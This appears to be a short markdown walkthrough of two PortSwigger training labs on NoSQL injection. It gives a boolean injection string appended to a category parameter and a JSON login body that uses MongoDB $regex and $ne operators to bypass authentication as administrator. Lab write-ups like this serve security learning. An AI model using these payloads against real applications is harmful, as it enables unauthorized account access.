<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-detection):<br>Detecting NoSQL injection

</summary>

- Solution

    1. Select a category.
    2. Append `'||'1'=='1`.

</details>

<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication):<br>Exploiting NoSQL operator injection to bypass authentication

</summary>

- Solution

    1. Log in as `wiener:peter`. Observe the JSON POST request.
    2. Tamper with it, to login as `administrator`. Get familiar with [MongoDB](https://www.mongodb.com/docs/manual/reference/operator/query/).
        ```json
        {
            "username": {
                "$regex":"admin.*"
            },
            "password": {
                "$ne": ""
            }
        }
        ```

</details>
